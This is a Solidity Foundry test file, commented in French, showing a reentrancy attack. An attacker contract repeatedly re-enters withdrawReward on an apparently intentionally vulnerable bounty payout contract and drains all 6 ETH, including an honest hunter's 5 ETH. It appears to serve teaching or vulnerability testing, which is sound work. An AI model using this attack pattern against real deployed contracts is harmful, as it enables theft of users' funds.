// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import {BountyPayout} from "../../src/vulnerable/BountyPayout.sol";

// Contrat de l'attaquant (hacker malveillant)
contract ReentrancyAttackerVuln {
    BountyPayout public payout;

    constructor(address _payout) {
        payout = BountyPayout(_payout);
    }

    function attack() external {
        payout.withdrawReward();
    }

    // Appelee automatiquement quand le contrat nous envoie des ETH
    receive() external payable {
        if (address(payout).balance >= 1 ether) {
            payout.withdrawReward(); // on rappelle avant que le solde soit a 0
        }
    }
}

contract ReentrancyVulnerableTest is Test {
    BountyPayout payout;
    ReentrancyAttackerVuln attackerContract;

    address company = makeAddr("company");
    address honestHunter = makeAddr("honestHunter");

    function setUp() public {
        payout = new BountyPayout();
        attackerContract = new ReentrancyAttackerVuln(address(payout));

        vm.deal(company, 10 ether);
        vm.startPrank(company);
        payout.depositReward{value: 5 ether}(honestHunter);              // hacker honnete : 5 ETH
        payout.depositReward{value: 1 ether}(address(attackerContract)); // attaquant : 1 ETH legitime
        vm.stopPrank();
    }

    function test_reentrancyDrainsContract() public {
        assertEq(address(payout).balance, 6 ether);
        console.log("Contrat avant attaque (ETH):", address(payout).balance / 1 ether);

        attackerContract.attack();

        console.log("Contrat apres attaque (ETH):", address(payout).balance / 1 ether);
        console.log("Attaquant a vole (ETH):", address(attackerContract).balance / 1 ether);

        // L'attaquant avait droit a 1 ETH, il en a vole 6
        assertEq(address(payout).balance, 0);
        assertEq(address(attackerContract).balance, 6 ether);

        // Le hacker honnete ne peut plus retirer ses 5 ETH
        vm.prank(honestHunter);
        vm.expectRevert();
        payout.withdrawReward();
    }
}

